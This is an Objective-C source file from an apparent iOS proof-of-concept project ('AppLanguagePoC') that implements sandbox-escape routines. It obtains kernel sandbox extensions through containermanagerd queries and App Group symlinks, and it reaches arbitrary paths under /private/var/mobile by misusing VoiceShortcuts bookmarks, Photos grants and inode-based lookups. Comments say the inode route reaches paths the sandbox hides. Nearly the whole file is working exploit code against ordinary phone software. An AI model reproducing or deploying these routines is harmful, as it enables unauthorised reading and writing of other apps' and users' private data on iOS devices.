//
//  ALAccess.m
//  AppLanguagePoC
//
//  Access acquisition only. See ALAccess.h.
//

#import "ALAccess.h"
#import "SigningGroups.h"
#import "worse_query.h"
#import "Hotd0gShim.h"

#import <dlfcn.h>
#import <errno.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <unistd.h>

@implementation ALGrantResult
@end

static NSMutableArray<NSNumber *> *gWorseQueryHandles;

static NSString *ALFirstUsableAppGroup(void) {
    for (NSString *group in (YumEditSigningGroups() ?: @[])) {
        NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
        if (url) return group;
    }
    return nil;
}

NSArray<NSString *> *ALAvailableAppGroups(void) {
    return YumEditSigningGroups() ?: @[];
}

NSString *ALOperatingSystemVersionString(void) {
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    return [NSString stringWithFormat:@"%ld.%ld.%ld",
            (long)v.majorVersion, (long)v.minorVersion, (long)v.patchVersion];
}

NSString *ALOperatingSystemBuildString(void) {
    char buffer[128] = {0};
    size_t length = sizeof(buffer);
    if (sysctlbyname("kern.osversion", buffer, &length, NULL, 0) != 0) {
        return @"unknown";
    }
    return [NSString stringWithUTF8String:buffer] ?: @"unknown";
}

static NSString *ALDescribeError(int code) {
    switch (code) {
        case -255: return @"target does not exist (lstat failed)";
        case -1: return @"no usable App Group container (check the application-groups entitlement)";
        case -2: return @"containermanager symbols unavailable";
        case -3: return @"container_query_create failed";
        case -4: return @"could not create symlink in App Group Library/Caches";
        case -5: return @"query rejected by containermanagerd";
        case -6: return @"kernel refused a sandbox extension";
        default: return [NSString stringWithFormat:@"unknown error %d", code];
    }
}

static BOOL ALTargetExists(NSString *target) {
    struct stat st;
    return target.length && lstat(target.fileSystemRepresentation, &st) == 0;
}

static NSString *ALNormalizedPrivatePath(NSString *path) {
    if (![path isKindOfClass:NSString.class] || !path.length) return @"";
    NSString *p = [path stringByStandardizingPath];
    while (p.length > 1 && [p hasSuffix:@"/"]) p = [p substringToIndex:p.length - 1];
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL ALResolvedMatches(NSString *target, NSString *resolved) {
    return resolved.length > 0 &&
        [ALNormalizedPrivatePath(target) isEqualToString:ALNormalizedPrivatePath(resolved)];
}

static ALGrantResult *ALGrantWorseQuery(NSString *target) {
    ALGrantResult *out = [ALGrantResult new];
    out.route = ALRouteWorseQuery;
    out.target = target;
    out.ok = NO;
    out.handle = -1;
    out.detail = @"";

    NSString *group = ALFirstUsableAppGroup();
    if (!group) {
        NSArray<NSString *> *groups = ALAvailableAppGroups();
        out.detail = [NSString stringWithFormat:
            @"worse_query: no App Group containerURL. signed groups=%@",
            groups.count ? [groups componentsJoinedByString:@","] : @"(none)"];
        return out;
    }
    if (!ALTargetExists(target)) {
        out.detail = [NSString stringWithFormat:@"worse_query: target missing (%s) group=%@",
                      strerror(errno), group];
        return out;
    }

    // iOS 26.x has been reported to need the alternate operation flags. Try the
    // default first (what YumEdit uses), then the alternate once.
    NSMutableArray<NSString *> *attempts = [NSMutableArray array];
    int64_t handle = -1;
    BOOL usedAlt = NO;
    for (int alt = 0; alt <= 1; alt++) {
        errno = 0;
        handle = worse_query(target, group, alt == 1, false);
        [attempts addObject:[NSString stringWithFormat:@"flags=%@ -> %lld (%@)",
                             alt ? @"alt" : @"default", (long long)handle,
                             handle >= 0 ? @"ok" : ALDescribeError((int)handle)]];
        if (handle >= 0) { usedAlt = (alt == 1); break; }
    }

    if (handle >= 0) {
        if (!gWorseQueryHandles) gWorseQueryHandles = [NSMutableArray array];
        [gWorseQueryHandles addObject:@(handle)];
        BOOL readable = access(target.fileSystemRepresentation, R_OK) == 0;
        BOOL writable = access(target.fileSystemRepresentation, W_OK) == 0;
        BOOL listable = access(target.fileSystemRepresentation, R_OK | X_OK) == 0;
        out.ok = YES;
        out.handle = handle;
        out.detail = [NSString stringWithFormat:
            @"worse_query: group=%@ handle=%lld flags=%@ readable=%d writable=%d listable=%d",
            group, (long long)handle, usedAlt ? @"alt" : @"default", readable, writable, listable];
    } else {
        out.detail = [NSString stringWithFormat:@"worse_query: failed group=%@ attempts=[%@]",
                      group, [attempts componentsJoinedByString:@"; "]];
    }
    return out;
}

static NSString *ALDescribeDictionary(NSDictionary *r, NSArray<NSString *> *keys) {
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    for (NSString *key in keys) {
        id value = r[key];
        if (!value) continue;
        [parts addObject:[NSString stringWithFormat:@"%@=%@", key, value]];
    }
    return [parts componentsJoinedByString:@" "];
}

static ALGrantResult *ALGrantSplork(NSString *target) {
    ALGrantResult *out = [ALGrantResult new];
    out.route = ALRouteSplork;
    out.target = target;
    out.ok = NO;
    out.handle = -1;
    out.detail = @"";

    if (!ALTargetExists(target)) {
        out.detail = [NSString stringWithFormat:@"splork: target not lstat-able before grant (%s)",
                      strerror(errno)];
        // The inode route can still reach paths the sandbox hides; do not stop here.
    }

    NSDictionary *connect = hd_connect();
    NSString *connectDetail = ALDescribeDictionary(connect,
        @[@"ok", @"protocolReal", @"control", @"error"]);
    NSMutableArray<NSString *> *attempts = [NSMutableArray array];
    [attempts addObject:[NSString stringWithFormat:@"connect[%@]", connectDetail]];

    // 1. If the path is already stat-able, the direct bookmark route is the
    //    smallest operation (VoiceShortcuts resolveBookmarkData:).
    if (ALTargetExists(target)) {
        NSDictionary *r = hd_grant(target);
        [attempts addObject:[NSString stringWithFormat:@"bookmark[%@]",
            ALDescribeDictionary(r, @[@"ok", @"stage", @"tokenClass", @"tokenBytes",
                                       @"error", @"resolvedPath"])]];
        if ([r[@"ok"] boolValue] && ALResolvedMatches(target, r[@"resolvedPath"])) {
            out.ok = YES;
            out.detail = [NSString stringWithFormat:@"splork: %@", [attempts componentsJoinedByString:@" "]];
            return out;
        }
        if ([r[@"ok"] boolValue]) {
            [attempts addObject:@"bookmark resolved-path mismatch"];
        }
    }

    // 2. Known traversal routes.
    if ([target hasPrefix:@"/private/var/mobile/Containers"] ||
        [target hasPrefix:@"/private/var/mobile/Media"]) {
        NSDictionary *r = hd_photos_grant(target);
        [attempts addObject:[NSString stringWithFormat:@"photos[%@]",
            ALDescribeDictionary(r, @[@"ok", @"state", @"url", @"tokenClass", @"tokenBytes",
                                       @"writable", @"error", @"beforeOpenError", @"afterOpenError",
                                       @"urlMatches"])]];
        if ([r[@"ok"] boolValue] && ALResolvedMatches(target, r[@"url"])) {
            out.ok = YES;
            out.detail = [NSString stringWithFormat:@"splork: %@", [attempts componentsJoinedByString:@" "]];
            return out;
        }
        if ([r[@"ok"] boolValue]) {
            [attempts addObject:@"photos resolved-path mismatch"];
        }
    } else if ([target hasPrefix:@"/private/var/mobile/Library"]) {
        NSDictionary *r = hd_fid_grant(target);
        [attempts addObject:[NSString stringWithFormat:@"fid[%@]",
            ALDescribeDictionary(r, @[@"ok", @"state", @"stage", @"resolved", @"ino",
                                       @"tokenClass", @"tokenBytes", @"writable", @"entries",
                                       @"detail"])]];
        if ([r[@"ok"] boolValue] && ALResolvedMatches(target, r[@"resolved"])) {
            out.ok = YES;
            out.detail = [NSString stringWithFormat:@"splork: %@", [attempts componentsJoinedByString:@" "]];
            return out;
        }
        if ([r[@"ok"] boolValue]) {
            [attempts addObject:@"fid resolved-path mismatch"];
        }
    } else {
        [attempts addObject:@"no traversal route for this prefix"];
    }

    out.detail = [NSString stringWithFormat:@"splork: failed %@",
                  [attempts componentsJoinedByString:@" "]];
    return out;
}

ALGrantResult *ALAcquireAccess(ALRoute route, NSString *target) {
    if (!target.length) {
        ALGrantResult *out = [ALGrantResult new];
        out.route = route;
        out.target = @"";
        out.detail = @"empty target";
        return out;
    }
    if (route == ALRouteWorseQuery) return ALGrantWorseQuery(target);
    if (route == ALRouteSplork) return ALGrantSplork(target);

    ALGrantResult *out = [ALGrantResult new];
    out.route = route;
    out.target = target;
    out.detail = [NSString stringWithFormat:@"unknown route %ld", (long)route];
    return out;
}

ALGrantResult *ALAcquireSplorkArbitrary(NSString *target) {
    ALGrantResult *out = [ALGrantResult new];
    out.route = ALRouteSplork;
    out.target = target;
    out.ok = NO;
    out.handle = -1;
    out.detail = @"";

    if (!target.length) {
        out.detail = @"empty target";
        return out;
    }

    NSMutableArray<NSString *> *attempts = [NSMutableArray array];

    // 1. Smallest operation when the path can be stat'd: VoiceShortcuts bookmark.
    if (ALTargetExists(target)) {
        NSDictionary *r = hd_grant(target);
        [attempts addObject:[NSString stringWithFormat:@"bookmark[%@]",
            ALDescribeDictionary(r, @[@"ok", @"stage", @"tokenClass", @"tokenBytes",
                                       @"error", @"resolvedPath"])]];
        if ([r[@"ok"] boolValue] && ALResolvedMatches(target, r[@"resolvedPath"])) {
            out.ok = YES;
            out.detail = [NSString stringWithFormat:@"splork-arbitrary: %@",
                          [attempts componentsJoinedByString:@" "]];
            return out;
        }
        if ([r[@"ok"] boolValue]) {
            [attempts addObject:@"bookmark resolved-path mismatch"];
        }
    } else {
        [attempts addObject:@"bookmark skipped (path not lstat-able)"];
    }

    // 2. LocalStorage fid=<inode>. The inode sweep in hd_fid_grant can take about
    //    10 seconds on its first call; it only enumerates and stats.
    NSDictionary *r = hd_fid_grant(target);
    [attempts addObject:[NSString stringWithFormat:@"fid[%@]",
        ALDescribeDictionary(r, @[@"ok", @"state", @"stage", @"resolved", @"ino",
                                   @"tokenClass", @"tokenBytes", @"writable", @"entries",
                                   @"detail"])]];
    if ([r[@"ok"] boolValue] && ALResolvedMatches(target, r[@"resolved"])) {
        out.ok = YES;
    } else if ([r[@"ok"] boolValue]) {
        [attempts addObject:@"fid resolved-path mismatch"];
    }

    out.detail = [NSString stringWithFormat:@"splork-arbitrary: %@",
                  [attempts componentsJoinedByString:@" "]];
    return out;
}

void ALReleaseAllGrants(void) {
    for (NSNumber *handle in gWorseQueryHandles) {
        worse_query_release(handle.longLongValue);
    }
    [gWorseQueryHandles removeAllObjects];
}
